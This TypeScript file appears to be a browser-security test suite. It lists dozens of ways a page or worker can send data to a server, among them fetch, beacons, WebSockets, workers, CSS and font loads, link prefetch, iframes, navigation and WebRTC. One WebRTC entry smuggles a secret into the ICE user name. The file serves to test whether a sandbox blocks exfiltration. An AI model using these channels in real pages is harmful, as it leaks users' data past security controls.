// Every way we know to send data out of a page or a worker.
//
// Playwright sends the source of each `run` function to the browser, so a function can only use its
// arguments and what the browser provides. Nobody looks at what it returns or throws: the only
// evidence is what the servers received.

type Attributes = Record<string, string>;
export type Input = { url: string; tag: string; attributes: Attributes };
export type Place = 'page' | 'worker';

export type Attempt = {
  name: string;
  places: Place[];
  run: (input: Input) => unknown;
  tag?: string;
  attributes?: Attributes;
  /**
   * Where the data goes. By default to an HTTP server, with the marker in the URL.
   * 'udp': the marker is inside a packet. 'own ... port': the server cannot read our marker, so
   * the attempt gets a port that nothing else uses.
   */
  channel?: 'udp' | 'own udp port' | 'own tcp port';
  /** Chromium only does this for the tab in front, so no other attempt may run meanwhile. */
  alone?: true;
  /** The tab moves or opens another one, so it cannot be used for the next attempt. */
  leaves?: true;
};

const both: Place[] = ['page', 'worker'];
const page: Place[] = ['page'];
const worker: Place[] = ['worker'];

/** URL is replaced by the real one, in the browser. */
function element(name: string, tag: string, attributes: Attributes): Attempt {
  return { name, places: page, run: addElement, tag, attributes };
}

function addElement({ url, tag, attributes }: Input) {
  const node = document.createElement(tag);
  for (const [name, value] of Object.entries(attributes)) {
    node.setAttribute(name, value.replace('URL', url));
  }
  const parent = tag === 'link' || tag === 'meta' ? document.head : document.body;
  parent.append(node);
  if (tag === 'a') node.click();
}

export const attempts: Attempt[] = [
  // Requests made by code.
  { name: 'fetch GET', places: both, run: ({ url }) => fetch(url) },
  {
    name: 'fetch POST',
    places: both,
    run: ({ url }) => fetch(url, { method: 'POST', body: 'secret' }),
  },
  { name: 'fetch no-cors', places: both, run: ({ url }) => fetch(url, { mode: 'no-cors' }) },
  { name: 'fetch keepalive', places: both, run: ({ url }) => fetch(url, { keepalive: true }) },
  {
    name: 'XMLHttpRequest',
    places: both,
    run: ({ url }) => {
      const request = new XMLHttpRequest();
      request.open('GET', url);
      request.send();
    },
  },
  {
    name: 'sendBeacon',
    places: page,
    run: ({ url }) => {
      navigator.sendBeacon(url, 'secret');
    },
  },
  {
    name: 'WebSocket',
    places: both,
    run: ({ url }) => {
      new WebSocket(url.replace('http', 'ws'));
    },
  },
  {
    name: 'EventSource',
    places: both,
    run: ({ url }) => {
      new EventSource(url);
    },
  },
  {
    name: 'WebTransport',
    places: both,
    channel: 'own udp port',
    run: ({ url }) => {
      new WebTransport(url.replace('http', 'https'));
    },
  },

  // Scripts and workers.
  element('script src', 'script', { src: 'URL' }),
  { name: 'dynamic import', places: page, run: ({ url }) => import(url) },
  {
    // The listener is in a temporary copy of the app, see instrument.ts.
    name: 'dynamic import',
    places: worker,
    run: ({ url }) => {
      dispatchEvent(new MessageEvent('test-import', { data: url }));
    },
  },
  {
    name: 'new Worker',
    places: both,
    run: ({ url }) => {
      new Worker(url);
    },
  },
  {
    name: 'new SharedWorker',
    places: page,
    run: ({ url }) => {
      new SharedWorker(url);
    },
  },
  {
    name: 'importScripts',
    places: worker,
    run: ({ url }) => {
      (globalThis as unknown as { importScripts: (url: string) => void }).importScripts(url);
    },
  },
  {
    name: 'importScripts in a blob worker',
    places: both,
    run: ({ url }) => {
      const code = new Blob([`importScripts(${JSON.stringify(url)})`]);
      new Worker(URL.createObjectURL(code));
    },
  },
  {
    name: 'service worker',
    places: page,
    run: ({ url }) => {
      navigator.serviceWorker.register(url);
    },
  },

  // Styles, images, fonts and media.
  {
    name: 'Image',
    places: page,
    run: ({ url }) => {
      new Image().src = url;
    },
  },
  {
    name: 'CSS background-image',
    places: page,
    run: ({ url }) => {
      document.body.style.backgroundImage = `url("${url}")`;
    },
  },
  {
    name: 'CSS @import',
    places: page,
    run: ({ url }) => {
      document.styleSheets[0]?.insertRule(`@import url("${url}")`, 0);
    },
  },
  {
    name: 'FontFace',
    places: both,
    run: ({ url }) => {
      new FontFace('leak', `url("${url}")`).load();
    },
  },
  element('video', 'video', { src: 'URL', preload: 'auto' }),
  element('audio', 'audio', { src: 'URL', preload: 'auto' }),

  // Links that the browser follows by itself.
  element('link stylesheet', 'link', { rel: 'stylesheet', href: 'URL' }),
  element('link preload', 'link', { rel: 'preload', as: 'script', href: 'URL' }),
  element('link modulepreload', 'link', { rel: 'modulepreload', href: 'URL' }),
  element('link prefetch', 'link', { rel: 'prefetch', href: 'URL' }),
  element('link manifest', 'link', { rel: 'manifest', href: 'URL' }),
  {
    name: 'link icon',
    places: page,
    run: ({ url }) => {
      document.querySelector('link[rel=icon]')?.setAttribute('href', url);
    },
  },
  {
    ...element('link preconnect', 'link', { rel: 'preconnect', href: 'URL' }),
    channel: 'own tcp port',
  },
  {
    ...element('link dns-prefetch', 'link', { rel: 'dns-prefetch', href: 'URL' }),
    channel: 'own tcp port',
  },
  {
    name: 'speculation rules prefetch',
    places: page,
    alone: true,
    run: ({ url }) => {
      const script = document.createElement('script');
      script.type = 'speculationrules';
      script.textContent = JSON.stringify({ prefetch: [{ urls: [url], eagerness: 'immediate' }] });
      document.head.append(script);
    },
  },

  // Documents inside the page.
  element('iframe', 'iframe', { src: 'URL' }),
  element('object', 'object', { data: 'URL', type: 'text/html' }),
  element('embed', 'embed', { src: 'URL', type: 'text/html' }),

  // WebRTC, over UDP.
  {
    name: 'WebRTC STUN server',
    places: page,
    channel: 'own udp port',
    run: async ({ url }) => {
      const connection = new RTCPeerConnection({
        iceServers: [{ urls: `stun:${new URL(url).host}` }],
      });
      Object.assign(window, { connection }); // Keeps it alive.
      connection.createDataChannel('leak');
      await connection.setLocalDescription();
    },
  },
  {
    // The page writes the answer of the "other side" itself: the attacker's address, and the secret
    // as user name. The browser then sends that name in every connection check.
    name: 'WebRTC ICE user name',
    places: page,
    channel: 'udp',
    run: async ({ url }) => {
      const { host, hostname, port, search } = new URL(url);
      const connection = new RTCPeerConnection({ iceServers: [{ urls: `stun:${host}` }] });
      const other = new RTCPeerConnection();
      Object.assign(window, { connection, other }); // Keeps them alive.
      connection.createDataChannel('leak');
      await connection.setLocalDescription();
      if (connection.localDescription)
        await other.setRemoteDescription(connection.localDescription);
      const answer = await other.createAnswer();
      const sdp = answer.sdp?.replace(/a=ice-ufrag:.*/, `a=ice-ufrag:${search.slice(1)}`) ?? '';
      await connection.setRemoteDescription({ type: 'answer', sdp });
      await connection.addIceCandidate({
        candidate: `candidate:1 1 udp 2130706431 ${hostname} ${port} typ host`,
        sdpMLineIndex: 0,
      });
    },
  },

  // Navigation: the page leaves, or opens another one.
  {
    name: 'form submit',
    places: page,
    leaves: true,
    run: ({ url }) => {
      const form = document.createElement('form');
      Object.assign(form, { action: url, method: 'POST', target: '_blank' });
      document.body.append(form);
      form.submit();
    },
  },
  element('a ping', 'a', { ping: 'URL', href: '#here' }),
  { ...element('a click', 'a', { href: 'URL' }), leaves: true },
  {
    ...element('meta refresh', 'meta', { 'http-equiv': 'refresh', content: '0;url=URL' }),
    leaves: true,
  },
  {
    name: 'window.open',
    places: page,
    leaves: true,
    run: ({ url }) => {
      window.open(url);
    },
  },
  {
    name: 'location',
    places: page,
    leaves: true,
    run: ({ url }) => {
      location.href = url;
    },
  },
];
